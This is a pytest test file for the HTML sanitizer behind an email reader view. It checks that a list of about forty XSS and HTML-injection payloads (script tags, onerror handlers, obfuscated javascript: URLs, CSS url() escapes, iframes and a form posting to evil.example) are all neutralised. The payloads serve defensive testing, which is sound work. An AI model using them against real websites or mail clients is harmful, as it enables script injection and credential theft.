"""Tests for the reader view (backend/reader_view/): the safe copy of the email.

The most important part: a battery of known attack tricks. After the safe copy, NONE may remain —
no code that can run, nothing that loads from the internet, no clickable address.
"""

import re
from html.parser import HTMLParser

import pytest

from conftest import split_sample
from email_parsing.split_email import split_email
from reader_view.clean_css import clean_css
from reader_view.safe_html import KEEP_ATTRIBUTES, KEEP_TAGS, make_safe_html

ATTACKS = [
    '<script>alert(1)</script>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)><circle r=5></svg>',
    '<svg><script>alert(1)</script></svg>',
    '<a href="javascript:alert(1)">x</a>',
    '<a href="jav&#x09;ascript:alert(1)">x</a>',
    '<a href=" JaVaScRiPt:alert(1)">x</a>',
    '<iframe src="https://evil.example/"></iframe>',
    '<iframe srcdoc="<script>alert(1)</script>"></iframe>',
    '<object data="https://evil.example/x.swf"></object>',
    '<embed src="https://evil.example/x.swf">after embed',
    '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
    '<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>',
    '<base href="https://evil.example/"><a href="page">x</a>',
    '<meta http-equiv="refresh" content="0;url=https://evil.example/">',
    '<link rel="stylesheet" href="https://evil.example/x.css">',
    '<style>@import "https://evil.example/x.css"; body { background: url(https://evil.example/p.gif) }</style>',
    '<div style="background:url(https://evil.example/p.gif)">x</div>',
    '<div style="background:u\\72l(https://evil.example/p.gif)">x</div>',
    '<div style="background:ur/**/l(https://evil.example/p.gif)">x</div>',
    '<div style="width: expression(alert(1))">x</div>',
    '<div style="behavior: url(x.htc); -moz-binding: url(x.xml)">x</div>',
    '<style></style><script>alert(1)</script>',
    '<style>x{}</style ><img src=x onerror=alert(1)>',
    '<form action="https://evil.example/steal"><input name=pw onfocus=alert(1) autofocus>'
    '<button formaction="javascript:alert(1)">go</button></form>',
    '<details open ontoggle=alert(1)>x</details>',
    '<body onload=alert(1)>x</body>',
    '<<script>script>alert(1)<</script>/script>',
    '<scr<script>ipt>alert(1)</scr</script>ipt>',
    '<img src="https://tracker.example/pixel.gif" width="1" height="1">',
    '<img src="x" srcset="https://evil.example/a.png 1x">',
    '<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">',
    '<video><source onerror=alert(1)></video>',
    '<table background="https://evil.example/bg.png"><tr><td>x</td></tr></table>',
    '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>',
    '<input type="image" src="https://evil.example/b.png">',
    '<div title="&quot;&gt;&lt;script&gt;alert(1)&lt;/script&gt;">x</div>',
    '<p id="x" class="y" data-href="https://evil.example/" xlink:href="https://evil.example/">x</p>',
    '<!-- <script>alert(1)</script> --><!--[if mso]><a href="https://evil.example/">x</a><![endif]-->',
    '<template><script>alert(1)</script></template>',
    '<textarea></textarea><script>alert(1)</script>',
]


class AttributeChecker(HTMLParser):
    """Reads the safe copy back the way a browser would, and collects every tag and attribute."""

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.tags, self.attributes, self.style_text = set(), [], []
        self.in_style = False

    def handle_starttag(self, tag, attrs):
        self.tags.add(tag)
        self.attributes += attrs
        self.in_style = tag == "style"

    def handle_endtag(self, tag):
        self.in_style = False

    def handle_data(self, data):
        if self.in_style:
            self.style_text.append(data)


def assert_safe(safe: str):
    checker = AttributeChecker()
    checker.feed(safe)
    allowed_tags = KEEP_TAGS | {"span"}
    our_marks = {"data-has-link", "data-link", "data-picture", "tabindex", "disabled"}
    assert checker.tags <= allowed_tags, checker.tags - allowed_tags
    for name, value in checker.attributes:
        assert name in KEEP_ATTRIBUTES | our_marks | {"src"}, name
        assert not name.startswith("on"), name   # onerror=, onload=, … — code that would run
        assert name not in ("href", "action", "formaction", "srcset", "background"), name
        value = (value or "").lower()
        if name == "src":
            assert value.startswith("data:image/") and "svg" not in value, value
        assert "javascript:" not in value and "http" not in value, (name, value)
    for css in checker.style_text + [v or "" for n, v in checker.attributes if n == "style"]:
        assert "url(" not in css.lower() and "@import" not in css.lower() and "expression" not in css.lower()
    # No dangerous tag can start anywhere. (Words like "onerror" may still appear as harmless TEXT —
    # inside an escaped title="…" or a CSS block — so attributes are checked above, by reading them.)
    lowered = safe.lower()
    for forbidden in ("<script", "<iframe", "<object", "<embed", "<svg", "<math", "<base", "<meta",
                      "<link", "<noscript", "<template"):
        assert forbidden not in lowered, forbidden


@pytest.mark.parametrize("attack", ATTACKS)
def test_attack_is_neutralised(attack):
    assert_safe(make_safe_html(attack, lambda written: 0, {}))


def test_all_attacks_in_one_email():
    email = "From: a@example.com\nContent-Type: text/html\n\n" + "\n".join(ATTACKS) + "<p>end of attacks</p>"
    safe = split_email(email.encode())["readerView"]["html"]
    assert_safe(safe)
    assert "end of attacks" in safe   # no attack may hide the rest of the email


@pytest.mark.parametrize("opener", ["<math>", "<svg>", "<noscript>", "<object>", "<map>", "<embed>"])
def test_unclosed_tag_does_not_hide_the_rest(opener):
    assert "still here" in make_safe_html(f"{opener}<p>still here</p>", lambda w: None, {})


def test_embed_without_end_tag_does_not_hide_the_rest():
    assert "after embed" in make_safe_html('<embed src="x.swf">after embed', lambda w: None, {})


# ---------- what is kept ----------

def reader_html(sample: str) -> tuple[str, list]:
    result = split_sample(sample)
    return result["readerView"]["html"], result["links"]


def test_links_point_to_the_right_entry_in_the_links_list():
    html, links = reader_html("17-links-in-html.eml")
    marks = dict(re.findall(r'data-link="(\d+)">([^<]*)<', html))
    shown_as = {text: links[int(number)]["realUrl"] for number, text in marks.items()}
    assert shown_as["https://www.mybank-example.com/login"] == "https://real-target.example/login"
    assert shown_as["relative link, made full by the base"] == "https://base-site.example/folder/relative/page.html"
    assert shown_as["mail"] == "mailto:boss@evil-mail.example"


def test_form_is_shown_disabled_and_marked():
    html, links = reader_html("17-links-in-html.eml")
    form_number = re.search(r'<form[^>]*data-link="(\d+)"', html).group(1)
    assert links[int(form_number)]["realUrl"] == "https://form-target.example/collect"
    assert 'disabled="disabled"' in html


def test_internet_pictures_blocked_inside_pictures_shown():
    html, _ = reader_html("17-links-in-html.eml")
    assert "md-blocked-image" in html and "pixel.gif" not in html
    html, _ = reader_html("08-inline-image.eml")
    assert '<img src="data:image/png;base64,' in html


def test_tracking_pixels_and_pictures_are_marked():
    html, links = reader_html("20-tracking-pixels.eml")
    pixels = re.findall(r'<span class="md-tracking-pixel" data-picture="1" data-link="(\d+)">', html)
    assert sorted(links[int(n)]["realUrl"] for n in pixels) == [
        "https://css-tracker.example/p.gif", "https://hidden-tracker.example/p.gif",
        "https://open-tracker.example/o/abc123",
    ]
    pictures = re.findall(r'<span class="md-blocked-image" data-picture="1" data-link="(\d+)"', html)
    assert sorted(links[int(n)]["realUrl"] for n in pictures) == [
        "https://banner.example/banner.png", "https://logo.example/logo.png",
    ]
    assert "tracker.example/" not in html.replace('data-link', '')  # no address of a picture is in the copy


def test_text_email_links_are_marked():
    html, links = reader_html("01-simple-phishing.eml")
    assert split_sample("01-simple-phishing.eml")["readerView"]["kind"] == "text"
    number = re.search(r'data-link="(\d+)">http://192\.168\.4\.20', html).group(1)
    assert links[int(number)]["realUrl"] == "http://192.168.4.20/paypal/login?session=8f2a9c"


def test_html_version_is_preferred_for_the_reader_view():
    result = split_sample("02-text-html-and-pdf.eml")
    assert result["readerView"]["kind"] == "html"
    assert result["content"]["source"] == "text"   # the Content tab still prefers the text version


def test_pasted_text_and_empty_message():
    assert split_email(b"Dear customer, click www.parcel-fee-example.com")["readerView"]["kind"] == "text"
    assert split_email(b"From: a@example.com\nSubject: nothing\n")["readerView"]["kind"] == "none"


def test_css_cleaning():
    assert clean_css("color: red; background: url(http://x/p.gif)") == "color: red; background: none"
    assert clean_css("background: u\\72l(http://x)") == "background: none"
    assert clean_css("background: ur/**/l(http://x)") == "background: none"
    assert clean_css("background: \\75\\72\\6c(http://x)") == "background: none"
    assert clean_css("a { color: blue } /* never closed " + "x" * 100_000) == "a { color: blue }"
